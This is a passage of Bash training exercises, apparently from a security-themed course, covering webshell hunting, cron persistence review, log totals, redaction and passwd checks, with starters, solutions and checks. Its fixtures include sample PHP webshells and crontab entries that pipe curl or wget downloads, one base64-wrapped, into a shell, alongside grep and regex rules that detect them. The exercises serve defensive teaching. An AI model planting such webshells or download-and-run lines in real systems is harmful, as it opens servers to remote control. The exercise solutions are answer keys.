- Each pattern ends with `)`.
- `;;` ends the lines that belong to it.
- `*)` on its own fits everything, so it goes last.
- `esac` ("case" backwards) marks the end.

## brief

The script is given a file name. Say what kind of file it is:

- ends in `.sh` or `.py`: `setup.sh is a script`
- ends in `.pdf` or `.docx`: `invoice.pdf is a document`
- anything else: `photo.png is unknown`

The first one is done for you.

## files

```args case=main
setup.sh
```

```args case=doc
invoice.pdf
```

```args case=word
letter.docx
```

```args case=other
photo.png
```

## starter

```bash starter
#!/bin/bash
case "$1" in
  *.sh|*.py)
    echo "$1 is a script"
    ;;
  # Add a pattern for documents, then one for everything else.
esac
```

## solution

```bash solution
#!/bin/bash
case "$1" in
  *.sh|*.py)
    echo "$1 is a script"
    ;;
  *.pdf|*.docx)
    echo "$1 is a document"
    ;;
  *)
    echo "$1 is unknown"
    ;;
esac
```

## hints

- Copy the three lines for scripts, and change the pattern to `*.pdf|*.docx)`.
- The pattern for "everything else" is `*)`.
- Every pattern needs its own `;;` at the end.

## debrief

A name only tells you what a file claims to be. Attackers send `invoice.pdf.sh` because people read the first ending and miss the last one. Your script does not fall for that: `*.sh` looks at the end of the name.

## check

- case main: A script
- case doc: A PDF
- case word: A Word document
- case other: Something else

@@@ level sh-06
title: Webshell hunt
act: 1
concepts: for loops, globs, case, grep -q, "$f"
read: bash-loops, bash-case

## learn

You know loops and `case`. The new part is asking `grep` a yes or no question.

`grep -q` prints nothing at all. It only tells `if` whether the text was found.

```file note.txt
Remember: buy milk
```

```bash run
if grep -q "milk" note.txt; then
  echo "note.txt mentions milk"
fi
```

There are no square brackets this time, because `if` is running a command and not a test.

Inside a loop, `continue` skips the rest of the lines and goes on to the next item. Use it once you have reported a file, so it is not reported twice.

## brief

Attackers who find an upload form try to plant a **webshell**: a script the web server will run. Check every file in `uploads/` (in the order the glob gives them):

- a name ending `.php`, `.phtml` or `.php5`: print `SUSPICIOUS <file> (php extension)`
- otherwise, content containing `<?php`: print `SUSPICIOUS <file> (php code inside)`

Then print `N suspicious of M files`. Some file names contain spaces, so quote `"$f"` everywhere.

## files

```file uploads/avatar.png
PNGfakeimagedata
```

```file uploads/shell.php
<?php system($_GET['cmd']); ?>
```

```file uploads/invoice.pdf
%PDF-1.4 fake invoice
```

```file uploads/logo.jpg
GIF89a<?php eval($_POST['x']); ?>
```

```file "uploads/holiday photo.jpg" case=spaced
JPEGfake
```

```file "uploads/my notes.phtml" case=spaced
<html>notes</html>
```

```file uploads/readme.txt case=spaced
Upload <?php files are blocked by the WAF, honest.
```

```remove uploads/shell.php case=spaced
```

## starter

```bash starter
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  case "$f" in
    *.php)
      echo "SUSPICIOUS $f (php extension)"
      suspicious=$((suspicious + 1))
      continue
      ;;
  esac
  # 1. Add the .phtml and .php5 endings to the pattern above.
  # 2. Here, use grep -q to look for '<?php' inside the file.
done
echo "$suspicious suspicious of $total files"
```

## solution

```bash solution
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  case "$f" in
    *.php|*.phtml|*.php5)
      echo "SUSPICIOUS $f (php extension)"
      suspicious=$((suspicious + 1))
      continue
      ;;
  esac
  if grep -q '<?php' "$f"; then
    echo "SUSPICIOUS $f (php code inside)"
    suspicious=$((suspicious + 1))
  fi
done
echo "$suspicious suspicious of $total files"
```

## hints

- Join patterns with `|`: `*.php|*.phtml|*.php5)`.
- `grep -q pattern "$f"` prints nothing; it just succeeds when the pattern is found, so it fits straight into `if`.
- Put the pattern `<?php` in single quotes so the shell leaves it alone.
- When the text is found, print the `(php code inside)` line and add one to `suspicious`, just as the `case` part does.

## debrief

`logo.jpg` is the dangerous one: a valid image header followed by PHP. Checking extensions alone misses it, and so do many upload filters. Real defences store uploads outside the web root, rename them, and never let the server execute them.

## check

- case main: The uploads folder
- case spaced: Names with spaces

@@@ level sh-21
title: Countdown
act: 2
concepts: arithmetic, for (( )), if, %
read: bash-arithmetic, bash-loops

## brief

A server restarts in `$1` minutes. Print one line per minute, counting **down** to 1, then `restart`.

- minutes that divide by 5: `15 minutes left`
- the last three: `3!`, `2!`, `1!`
- any other minute: just the number

If the argument is missing or is not a whole number, print `usage: main.sh MINUTES` and exit with status 2.

## files

```args case=main
7
```

```args case=long
15
```

```args case=word
soon
```

## starter

```bash starter
#!/bin/bash
minutes=$1
for ((m = 1; m <= minutes; m++)); do
  echo "$m"
done
```

## solution

```bash solution
#!/bin/bash
minutes=$1
if [[ ! $minutes =~ ^[0-9]+$ ]]; then
  echo "usage: main.sh MINUTES"
  exit 2
fi
for ((m = minutes; m > 0; m--)); do
  if ((m <= 3)); then
    echo "$m!"
  elif ((m % 5 == 0)); then
    echo "$m minutes left"
  else
    echo "$m"
  fi
done
echo "restart"
```

## hints

- `for ((m = minutes; m > 0; m--))` counts down.
- Inside `(( ))` you can write `m % 5 == 0` with no dollar sign.
- `[[ $minutes =~ ^[0-9]+$ ]]` is true for digits only. An empty value fails too.
- `exit 2` stops the script. By custom, 2 means "you called this wrongly".

## debrief

Check the input, then do the work. `(( ))` only handles whole numbers, which is why the check matters: a word inside it is treated as a variable name, not an error.

## check

- case main: Seven minutes
- case long: Fifteen minutes
- case word: Not a number
- exit word 2

@@@ level sh-22
title: Sort the inbox
act: 2
concepts: case, glob patterns, counters
read: bash-tests, bash-loops

## brief

`inbox.txt` lists file names, one per line. Count each kind with a `case` statement:

- `scripts`: `.sh`, `.ps1`, `.py`
- `archives`: `.zip`, `.gz`, `.7z`
- `documents`: `.pdf`, `.docx`, `.xlsx`
- `suspicious`: a document name followed by a script or `.exe` ending, such as `invoice.pdf.exe`
- `other`: the rest

Endings can be in capitals. Print all five lines in that order:

```text
scripts 2
archives 1
documents 2
suspicious 1
other 1
```

## files

```file inbox.txt
backup.sh
notes.txt
Invoice.PDF
invoice.pdf.exe
logs.tar.gz
scan.py
rota.xlsx
```

```file inbox.txt case=tricky
Report.docx.PS1
setup.exe
photo.zip.sh
pdf
a.7z
b.pdf.sh
.zip
```

## starter

```bash starter
#!/bin/bash
scripts=0
while read -r name; do
  case $name in
    *.sh) ((scripts++)) ;;
  esac
done < inbox.txt
echo "scripts $scripts"
```

## solution

```bash solution
#!/bin/bash
scripts=0 archives=0 documents=0 suspicious=0 other=0
while read -r name; do
  case ${name,,} in
    *.pdf.exe | *.pdf.sh | *.pdf.ps1 | *.pdf.py | \
    *.docx.exe | *.docx.sh | *.docx.ps1 | *.docx.py | \
    *.xlsx.exe | *.xlsx.sh | *.xlsx.ps1 | *.xlsx.py) ((suspicious++)) ;;
    *.sh | *.ps1 | *.py) ((scripts++)) ;;
    *.zip | *.gz | *.7z) ((archives++)) ;;
    *.pdf | *.docx | *.xlsx) ((documents++)) ;;
    *) ((other++)) ;;
  esac
done < inbox.txt
echo "scripts $scripts"
echo "archives $archives"
echo "documents $documents"
echo "suspicious $suspicious"
echo "other $other"
```

## hints

- `${name,,}` is the name in lower case.
- One branch can take several patterns: `*.zip | *.gz | *.7z)`.
- `case` stops at the first match, so put the most specific pattern first.
- `*.pdf.exe | *.pdf.sh | ...` works, if a little long.
- `*)` at the end catches everything else.

## debrief

A double ending is an old trick: many desktops hide the last part, so `invoice.pdf.exe` shows as `invoice.pdf`. Checking the final ending only would have missed the point.

## check

- case main: A normal inbox
- case tricky: Capitals, doubles and names with no ending
- require /case\s/: Use a case statement.

@@@ level sh-23
title: Line them up
act: 2
concepts: arrays, "${a[@]}", ${#a[@]}
read: bash-arrays

## brief

The script receives host names as arguments. Some contain spaces, so quoting matters. Using an array, print:

1. `count: N`
2. `first: X` and `last: X`
3. each host on its own line, numbered from 1, as `1) web01`
4. `reversed:` and the hosts in reverse order, joined with commas

With no arguments, print only `count: 0`.

## files

```args case=main
web01
db server
cam07
```

```args case=single
only one
```

```args case=none
```

## starter

```bash starter
#!/bin/bash
hosts=($@)
echo "count: ${#hosts[@]}"
```

## solution

```bash solution
#!/bin/bash
hosts=("$@")
echo "count: ${#hosts[@]}"
((${#hosts[@]})) || exit 0
echo "first: ${hosts[0]}"
echo "last: ${hosts[-1]}"
for i in "${!hosts[@]}"; do
  echo "$((i + 1))) ${hosts[i]}"
done
reversed=()
for ((i = ${#hosts[@]} - 1; i >= 0; i--)); do
  reversed+=("${hosts[i]}")
done
joined=$(printf ',%s' "${reversed[@]}")
echo "reversed: ${joined:1}"
```

## hints

- `hosts=($@)` splits `db server` in two. `hosts=("$@")` keeps each argument whole.
- `${hosts[0]}` is the first item and `${hosts[-1]}` the last.
- `"${!hosts[@]}"` gives the positions: 0, 1, 2.
- `reversed+=("$host")` adds to the end of a list. Loop over the positions from the last to 0.
- `printf ',%s' "${reversed[@]}"` puts a comma before every item. `${joined:1}` drops the first one.

## debrief

`"${array[@]}"`, with the quotes, is the only form that keeps each item whole. Almost every bug with spaces in file names is a missing pair of quotes around it.

## check

- case main: Three hosts, one with a space
- case single: Just one
- case none: No arguments

@@@ level sh-24
title: Settings file
act: 2
concepts: while read, IFS, skipping lines
read: bash-loops, bash-tests

## brief

Read `app.conf`, which holds `key=value` lines. Ignore blank lines and lines that start with `#`. Values may contain `=`.

Print each setting as `key -> value`, except that any key containing `password`, `token` or `secret` prints `key -> ********`. Finish with `N settings, M hidden`.

Do not use `source`: it would run whatever is in the file.

## files

```file app.conf
# web front end
host=web01
port=8080

db_password=hunter2
start=./run --mode=fast
api_token=abc=123
```

```file app.conf case=small
#port=1
name=
```

## starter

```bash starter
#!/bin/bash
total=0
while read -r line; do
  echo "$line"
done < app.conf
```

## solution

```bash solution
#!/bin/bash
total=0 hidden=0
while IFS= read -r line; do
  [[ -z $line || $line == \#* ]] && continue
  key=${line%%=*}
  value=${line#*=}
  if [[ $key =~ password|token|secret ]]; then
    value='********'
    ((hidden++))
  fi
  ((total++))
  echo "$key -> $value"
done < app.conf
echo "$total settings, $hidden hidden"
```

## hints

- `continue` skips to the next line.
- `[[ $line == \#* ]]` matches a comment line.
- `${line%%=*}` is everything before the **first** `=`. `${line#*=}` is everything after it.
- `[[ $key =~ password|token|secret ]]` tests for any of the three.
- Quote the stars, or Bash may swap them for file names.

## debrief

Reading a file as data is safe. `source app.conf` is not: a line such as `x=$(some command)` would run with your permissions. Masking secrets in output keeps them out of logs and screenshots.

## check

- case main: Comments, blanks and secrets
- case small: An empty value
- forbid /(^|\s)(source|\.)\s+\S*app\.conf/m: Do not run the settings file. Read it line by line.

@@@ level sh-25
title: Cut and trim
act: 2
concepts: ${v##}, ${v%}, ${v/}, substrings
read: bash-strings

## brief

`paths.txt` lists full paths to evidence files. For each one, print the parts separated by ` | `:

1. the folder
2. the file name without its last ending
3. the last ending in upper case, or `NONE` if there is no ending
4. the first 8 characters of the file name

```text
/cases/0042 | disk.image | GZ | disk.ima
```

Do it with Bash parameter expansion only, not `basename`, `sed`, `cut` or `awk`.

## files

```file paths.txt
/cases/0042/disk.image.gz
/cases/0042/notes
/srv/evidence.old/memory.raw
```

```file paths.txt case=more
/a/b.c/d
/x/y/longfilename.tar
```

## starter

```bash starter
#!/bin/bash
while read -r path; do
  folder=${path%/*}
  echo "$folder"
done < paths.txt
```

## solution

```bash solution
#!/bin/bash
while IFS= read -r path; do
  folder=${path%/*}
  file=${path##*/}
  stem=${file%.*}
  ending=NONE
  if [[ $file == *.* ]]; then
    ending=${file##*.}
    ending=${ending^^}
  fi
  echo "$folder | $stem | $ending | ${file:0:8}"
done < paths.txt
```

## hints

- `#` cuts from the front and `%` from the back. Doubled, they cut as much as they can.
- `${path##*/}` leaves the file name.
- `${file%.*}` drops the last ending. With no dot, it changes nothing.
- `${ending^^}` is upper case, and `${file:0:8}` is the first eight characters.

## debrief

Parameter expansion runs inside Bash, so there is no new process for each line. Over a hundred thousand paths, that turns minutes into seconds.

## check

- case main: Three kinds of path
- case more: A dot in the folder name
- forbid /\b(basename|dirname|sed|awk|cut|python3?|perl)\b/: Use parameter expansion only.

@@@ level sh-26
title: Did it work?
act: 2
concepts: exit status, ||, &&, >&2
read: bash-errors, bash-functions

## brief

Every command reports success (`0`) or failure (anything else). Write the function `check_file PATH`:

- prints `ok PATH` and returns 0 if the file exists and is not empty
- prints `empty PATH` and returns 1 if it exists but has nothing in it
- prints `missing PATH` to **standard error** and returns 2 if it is not there

Then check `a.log`, `b.log` and `c.log` in that order. At the end print `N problems`, and make the script itself exit with status 1 if there were any.

## files

```file a.log
started
```

```file b.log nonl
```

```file b.log case=fine
ready
```

```file c.log case=fine
ready
```

## starter

```bash starter
#!/bin/bash
check_file() {
  echo "ok $1"
}

problems=0
for file in a.log b.log c.log; do
  check_file "$file"
done
echo "$problems problems"
```

## solution

```bash solution
#!/bin/bash
check_file() {
  if [[ ! -e $1 ]]; then
    echo "missing $1" >&2
    return 2
  elif [[ ! -s $1 ]]; then
    echo "empty $1"
    return 1
  fi
  echo "ok $1"
}

problems=0
for file in a.log b.log c.log; do
  check_file "$file" || problems=$((problems + 1))
done
echo "$problems problems"
((problems == 0))
```

## hints

- `-e` asks whether a path exists. `-s` asks whether it has any content.
- `return 2` sets a function's exit status.
- `check_file "$file" || problems=$((problems + 1))` counts failures.
- `>&2` sends a message to standard error.
- A script ends with the status of its last command, or use `exit 1`.

## debrief

Other tools rely on your exit status: `cron`, CI jobs and `&&` chains only see that number. Error text goes to standard error so that it never mixes with data in a pipe.

## check

- case main: One fine, one empty, one missing
- case fine: All present
- exit main 1

@@@ level sh-07
title: Bytes per IP
act: 3
concepts: awk arrays, END blocks, sort -k
read: bash-awk

## brief

A data leak often shows up as one client downloading far more than anyone else. In the web server's `access.log`, field 1 is the client IP and field 10 is the response size in bytes.

Total the bytes per IP and print every IP with its total, largest first:

```text
203.0.113.77 4483244
10.0.4.20 5120
```

Some responses have `-` as their size (no body): count those as 0.

## files

```file access.log
10.0.4.20 - - [14/Mar/2025:02:32:10 +0000] "GET /dashboard HTTP/1.1" 200 5120
203.0.113.77 - - [14/Mar/2025:02:28:00 +0000] "GET / HTTP/1.1" 200 1043
203.0.113.77 - - [14/Mar/2025:02:28:05 +0000] "GET /admin/backup.zip HTTP/1.1" 200 4482201
198.51.100.23 - - [14/Mar/2025:02:29:00 +0000] "GET /wp-login.php HTTP/1.1" 404 162
198.51.100.23 - - [14/Mar/2025:02:29:01 +0000] "HEAD /wp-admin/ HTTP/1.1" 301 -
```

```file access.log case=busy
192.0.2.10 - - [15/Mar/2025:10:00:00 +0000] "GET /a HTTP/1.1" 200 100
192.0.2.11 - - [15/Mar/2025:10:00:01 +0000] "GET /b HTTP/1.1" 200 900
192.0.2.10 - - [15/Mar/2025:10:00:02 +0000] "GET /c HTTP/1.1" 200 850
192.0.2.12 - - [15/Mar/2025:10:00:03 +0000] "GET /d HTTP/1.1" 304 -
192.0.2.11 - - [15/Mar/2025:10:00:04 +0000] "GET /e HTTP/1.1" 200 1
```

## starter

```bash starter
#!/bin/bash
awk '{ bytes[$1] += $10 } END { for (ip in bytes) print ip, bytes[ip] }' access.log
```

## solution

```bash solution
#!/bin/bash
awk '{ size = ($10 == "-") ? 0 : $10; bytes[$1] += size }
     END { for (ip in bytes) print ip, bytes[ip] }' access.log | sort -k2,2nr -k1,1
```

## hints

- In awk, `bytes[$1] += $10` adds the size to that IP's running total; the `END` block runs after the last line.
- `for (ip in bytes)` visits the IPs in no particular order, so sort afterwards: `sort -k2,2nr`.
- `($10 == "-") ? 0 : $10` picks 0 for a dash.
- Break ties by IP so the order is always the same: add `-k1,1`.

## debrief

awk treats `-` as 0 when you add it, so the starter happens to get the totals right, but relying on that hides real data problems. The unsorted output is the real bug: awk's `for (key in array)` order is not defined, and differs between awk versions.

## check

- case main: The sample log
- case busy: Another hour

@@@ level sh-08
title: Redact
act: 3
concepts: sed, regular expressions, s///g
read: bash-sed

## brief

Before a support ticket is shared with a vendor, personal data has to go. Use `sed` to print `ticket.txt` with:

- every IPv4 address replaced by `x.x.x.x`
- every email address replaced by `[email]`

`sed -E 's/pattern/replacement/g'` replaces every match on each line (`-E` turns on modern regex syntax). Two substitutions can share one sed: separate them with `;`.

## files

```file ticket.txt
Ticket 4471: user ana.ruiz@kestrel.example reports lockouts.
Source addresses: 203.0.113.9, 198.51.100.23 and 10.0.4.20.
Escalated by j.lee@kestrel.example to soc-team@kestrel.example.
Firmware v2.10.3 on the VPN appliance.
```

```file ticket.txt case=tricky
Contact: first.last+alerts@sub.example.co.uk (backup: ops@example.org)
Hosts 192.168.0.1/24 and 8.8.8.8:53 were contacted.
Build 1.2.3 is not an address.
```

## starter

```bash starter
#!/bin/bash
sed -E 's/[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+/x.x.x.x/' ticket.txt
```

## solution

```bash solution
#!/bin/bash
sed -E 's/[0-9]{1,3}(\.[0-9]{1,3}){3}/x.x.x.x/g; s/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/[email]/g' ticket.txt
```

## hints

- Without `g` at the end, `s///` only replaces the first match on each line.
- An IPv4 address is 1 to 3 digits, then three more groups of a dot and 1 to 3 digits: `[0-9]{1,3}(\.[0-9]{1,3}){3}`.
- An email is `name@domain.tld`: `[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`.
- A version number such as `2.10.3` has only three parts, so it should survive.

## debrief

Regex redaction is a safety net, not a guarantee: it misses IPv6, names, and anything in an unexpected format. Treat redacted output as "less sensitive", never "clean".

## check

- case main: The sample ticket
- case tricky: Plus addressing, ports and versions

@@@ level sh-09
title: Root twins
act: 3
concepts: awk -F, /etc/passwd fields
read: bash-awk, linux-accounts

## brief

A classic backdoor is a second account with **UID 0**: it is root under another name. The disk image of a suspect server is mounted at `image/`. Read `image/etc/passwd` (fields separated by `:` are name, password, UID, GID, comment, home, shell) and print:

1. every account other than `root` with UID 0: `UID 0: toor`
2. every account whose shell lets it log in (anything except `/usr/sbin/nologin`, `/sbin/nologin` and `/bin/false`): `login: bob /bin/bash`

Print all the UID 0 lines first, then the login lines, each in file order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
toor:x:0:0::/root:/bin/sh
deploy:x:1001:1001:Deploy user:/home/deploy:/bin/bash
backup:x:34:34:backup:/var/backups:/bin/false
ana:x:1002:1002:Ana Ruiz:/home/ana:/bin/zsh
```

```file image/etc/passwd case=quiet
root:x:0:0:root:/root:/bin/bash
sshd:x:110:65534::/run/sshd:/sbin/nologin
svc:x:999:999::/opt/svc:/bin/false
```

## starter

```bash starter
#!/bin/bash
# -F: splits each line on colons, so $1 is the name and $3 the UID.
awk -F: '{print $1, $3, $7}' image/etc/passwd
```

## solution

```bash solution
#!/bin/bash
awk -F: '$3 == 0 && $1 != "root" {print "UID 0: " $1}' image/etc/passwd
awk -F: '$7 != "/usr/sbin/nologin" && $7 != "/sbin/nologin" && $7 != "/bin/false" {print "login: " $1, $7}' image/etc/passwd
```

## hints

- An awk rule is `condition {action}`: `$3 == 0 && $1 != "root" {print ...}`.
- Two separate awk commands make the "all UID 0 lines first" order easy.
- In awk, strings next to each other are joined: `print "UID 0: " $1`.

## debrief

UID 0 twins (`useradd -o -u 0`) and service accounts quietly given a real shell are both on every Linux persistence checklist. Working on a mounted image, rather than the live host, means a rootkit cannot lie to your tools.

## check

- case main: The suspect server
- case quiet: A clean server

@@@ level sh-10
title: Loose permissions
act: 3
concepts: find, -perm, -type
read: bash-find, linux-permissions

## brief

Two kinds of file permission are worth hunting on a web server:

- **world-writable** files (anyone can change them): `find ... -perm -0002`
- **setuid** programs (run with their owner's privileges): `find ... -perm -4000`

Search `srv/` for regular files of each kind and print them sorted, world-writable first:

```text
world-writable: srv/app/config.php
setuid: srv/tools/backup-helper
```

## files

```file srv/app/index.php mode=644
<?php echo "home"; ?>
```

```file srv/app/config.php mode=666
<?php $db = "prod"; ?>
```

```file srv/app/cache/session.dat mode=646
cache
```

```file srv/tools/backup-helper mode=4755 owner=root
ELF fake backup helper
```

```file srv/tools/report.sh mode=755
#!/bin/sh
echo report
```

```dir srv/uploads mode=777
```

```file srv/tools/netcheck mode=4711 owner=root case=more
ELF fake
```

```file srv/app/.env mode=777 case=more
SECRET=1
```

## starter

```bash starter
#!/bin/bash
find srv -type f
```

## solution

```bash solution
#!/bin/bash
find srv -type f -perm -0002 | sort | while read -r f; do echo "world-writable: $f"; done
find srv -type f -perm -4000 | sort | while read -r f; do echo "setuid: $f"; done
```

## hints

- `-perm -0002` means "at least the world-write bit is set"; `-perm -4000` means "the setuid bit is set".
- `-type f` keeps regular files only, so the world-writable `srv/uploads` directory is not listed.
- `find` lists files in no promised order: pipe through `sort`.
- `while read -r f; do echo "prefix: $f"; done` adds a prefix to each line.

## debrief

A world-writable `config.php` lets any local user change what the site runs; a setuid helper with a bug is a straight path to root. `find / -perm -4000 2>/dev/null` is one of the first commands in every Linux privilege-escalation checklist, for attackers and defenders alike.

## check

- case main: The web server tree
- case more: Hidden files and another helper

@@@ level sh-11
title: Cron review
act: 3
concepts: while read, [[ =~ ]], grep -n
read: bash-loops, bash-tests, linux-persistence

## brief

Cron is a favourite persistence spot. Review the crontab files under `image/` (in sorted order). For each line that is not blank and not a comment, report every reason it looks malicious:

- `download piped to shell`: `curl` or `wget` with a `| sh` or `| bash` later on the line
- `runs from temp`: mentions `/tmp/`, `/var/tmp/` or `/dev/shm/`
- `base64 decode`: contains `base64 -d` or `base64 --decode`

Print `file:line: reasons` with the reasons in that order, joined by `, `, then `N suspicious entries`.

## files

```file image/etc/crontab
# m h dom mon dow user command
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/var/spool/cron/crontabs/deploy
# deploy's jobs
0 3 * * * /home/deploy/bin/rotate-logs.sh
@reboot /dev/shm/.x/kworker >/dev/null 2>&1
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
```

```file image/var/spool/cron/crontabs/www-data case=more
* * * * * wget -q -O- http://198.51.100.20/m | sh -s /tmp/.cache
30 2 * * * /usr/bin/find /tmp -mtime +7 -delete
```

## starter

```bash starter
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    # Skip blanks and comments, then test the line against each rule.
  done < "$file"
done
echo "$count suspicious entries"
```

## solution

```bash solution
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    [[ -z "${line// /}" || $line == \#* ]] && continue
    reasons=()
    [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]] && reasons+=("download piped to shell")
    [[ $line =~ /tmp/|/var/tmp/|/dev/shm/ ]] && reasons+=("runs from temp")
    [[ $line =~ base64\ (-d|--decode) ]] && reasons+=("base64 decode")
    if [ "${#reasons[@]}" -gt 0 ]; then
      joined=$(printf '%s, ' "${reasons[@]}")
      echo "$file:$n: ${joined%, }"
      count=$((count + 1))
    fi
  done < "$file"
done
echo "$count suspicious entries"
```

## hints

- Skip a line with `[[ $line == \#* ]] && continue` for comments; `[[ -z "${line// /}" ]]` is true for blank lines.
- `[[ $line =~ regex ]]` tests a regular expression. Write the regex unquoted: `(curl|wget).*\|[[:space:]]*(ba)?sh`.
- Collect reasons in an array (`reasons+=("...")`), then join them with `printf '%s, ' "${reasons[@]}"` and trim the last `, ` with `${joined%, }`.
- `/tmp -mtime` in the clean-up job has no trailing slash after `tmp`, so it should not count as "runs from temp".

## debrief

The `base64` line decodes to another `curl | sh`: attackers wrap one layer around the obvious pattern to slip past simple greps. That is why reviews look for the wrapper techniques (decode, eval, temp paths) as well as the payloads themselves.

## check

- case main: Two crontabs
- case more: Another user's jobs

@@@ level sh-12
title: Private or public?
act: 3
concepts: functions, return codes, IFS, local
read: bash-functions, networking-ranges

## brief

Write the function `is_private IP`. It **returns** status 0 (true) for a private or loopback IPv4 address and 1 otherwise, printing nothing. Private here means:

- `10.0.0.0/8`, `172.16.0.0/12` (172.16 to 172.31), `192.168.0.0/16`
- loopback `127.0.0.0/8`

The checker calls your function for a list of addresses and prints the verdicts.

## starter

```bash starter
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  # return 0 for private ranges, 1 otherwise
  return 1
}
```

## solution

```bash solution
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  if [ "$a" -eq 10 ] || [ "$a" -eq 127 ]; then return 0; fi
  if [ "$a" -eq 172 ] && [ "$b" -ge 16 ] && [ "$b" -le 31 ]; then return 0; fi
  if [ "$a" -eq 192 ] && [ "$b" -eq 168 ]; then return 0; fi
  return 1
}
```

```bash tail
for ip in 10.1.2.3 172.15.0.1 172.16.0.1 172.31.255.255 172.32.0.1 192.168.1.20 192.169.0.1 127.0.0.1 8.8.8.8 203.0.113.9; do
  if is_private "$ip"; then echo "$ip private"; else echo "$ip public"; fi
done
```

## hints

- `IFS=. read -r a b c d <<< "$1"` splits the address on dots into four variables.
- `[ "$a" -eq 10 ]` compares numbers; chain tests with `&&` and `||`.
- 172.16.0.0/12 covers second octets 16 to 31 inclusive: `[ "$b" -ge 16 ] && [ "$b" -le 31 ]`.

## debrief

Knowing which addresses are internal is the first step of triage: a burst of failures from `10.x` is probably a broken script, while the same from a public address is an attack. Python's `ipaddress` has `is_private` built in; in shell you write it yourself, and the 172.16/12 edge is the usual mistake.

## check

- case main: Classifies every address

@@@ level sh-27
title: Toolbox
act: 4
concepts: functions, local, return values
read: bash-functions

## brief

Write three small functions. Each prints its answer and changes **no** variable outside itself:

- `max N...`: the largest of its whole-number arguments
- `join_by SEP ITEM...`: the items joined with `SEP`, which can be longer than one character
- `contains WORD ITEM...`: prints nothing, and succeeds only if `WORD` is one of the items

The checker sets variables with common names first and makes sure that they survive.

## starter

```bash starter
#!/bin/bash
max() {
  max=$1
  echo "$max"
}

join_by() {
  :
}

contains() {
  :
}
```

## solution

```bash solution
#!/bin/bash
max() {
  local best=$1 n
  for n in "$@"; do
    ((n > best)) && best=$n
  done
  echo "$best"
}

join_by() {
  local sep=$1 out=$2 item
  shift 2
  for item in "$@"; do
    out+=$sep$item
  done
  echo "$out"
}

contains() {
  local want=$1 item
  shift
  for item in "$@"; do
    [[ $item == "$want" ]] && return 0
  done
  return 1
}
```

```bash tail
i=I n=N item=ITEM out=OUT best=BEST sep=SEP want=WANT max=MAX result=RESULT word=WORD
max 3 9 2
max -5 -2 -9
max 7
join_by ', ' web01 'db server' cam07
join_by - one
contains ssh http ssh dns && echo "found ssh"
contains ss http ssh dns || echo "no ss"
contains '*' a b || echo "no star"
echo "$i $n $item $out $best $sep $want $max $result $word"
```

## hints

- `local name=value` keeps a variable inside the function.
- `shift` drops the first argument, so `"$@"` is what remains.
- Start `max` with the first argument, not 0, or negative numbers go wrong.
- `return 0` means yes and `return 1` means no.
- Quote the right-hand side in `[[ $item == "$want" ]]`, or `*` matches anything.

## debrief

Without `local`, every variable in Bash is global. Two functions that both use `i` will quietly break each other. Make `local` a habit.

## check

- case main: All three, with nothing leaking out

@@@ level sh-28
title: Look it up
act: 4
concepts: declare -A, associative arrays
read: bash-arrays

## brief

`owners.txt` maps a server to its team, as `web01 platform`. `alerts.txt` has one server name per line, and names repeat.

Count alerts per **team**. Servers with no owner count under `unowned`. Print the teams with the most alerts first, and alphabetically when counts are equal:

```text
4 platform
2 data
1 unowned
```

Read each file once, and use associative arrays.

## files

```file owners.txt
web01 platform
web02 platform
db01 data
hr01 people
```

```file alerts.txt
web01
db01
web02
web01
cam07
db01
web02
```

```file alerts.txt case=ties
hr01
db01
ghost1
ghost2
hr01
```

## starter

```bash starter
#!/bin/bash
declare -A owner
while read -r server team; do
  owner[$server]=$team
done < owners.txt

echo "${owner[web01]}"
```

## solution

```bash solution
#!/bin/bash
declare -A owner count
while read -r server team; do
  owner[$server]=$team
done < owners.txt

while read -r server; do
  team=${owner[$server]:-unowned}
  count[$team]=$((${count[$team]:-0} + 1))
done < alerts.txt

for team in "${!count[@]}"; do
  echo "${count[$team]} $team"
done | sort -k1,1nr -k2
```

## hints

- `declare -A` makes an array whose keys are words. Without it, every word becomes position 0.
- `${owner[$server]:-unowned}` supplies a value when there is none.
- `"${!count[@]}"` lists the keys, in no useful order.
- `sort -k1,1nr -k2` sorts by number, largest first, then by name.

## debrief

A lookup table beats running `grep` inside a loop: each file is read once however many alerts there are. When a script needs nested data or a lot of arithmetic, that is the time to move to Python.

## check

- case main: Three teams
- case ties: Equal counts
- require /declare\s+-A|local\s+-A|typeset\s+-A/: Use an associative array (declare -A).

@@@ level sh-29
title: Proper options
act: 4
concepts: getopts, OPTARG, shift, defaults
read: bash-getopts

## brief

Give a script real options. `main.sh [-v] [-l LEVEL] [-o FILE] HOST...`

- `-l` sets the level. The default is `info`.
- `-o` sets the output file. The default is `none`.
- `-v` turns on verbose. Options can be combined, as in `-vl warn`.
- everything left is a host

Print:

```text
level=info output=none verbose=no
host web01
```

For an unknown option, a missing value or no hosts at all, print `usage: main.sh [-v] [-l LEVEL] [-o FILE] HOST...` and exit with status 2.

## files

```args case=main
-l
warn
web01
db 02
```

```args case=joined
-vl
debug
-o
out.txt
web01
```

```args case=unknown
-x
web01
```

```args case=novalue
web01
-l
```

```args case=missing
-v
-l
```

## starter

```bash starter
#!/bin/bash
level=info
while getopts "l:" option; do
  case $option in
    l) level=$OPTARG ;;
  esac
done
echo "level=$level"
```

## solution

```bash solution
#!/bin/bash
usage() {
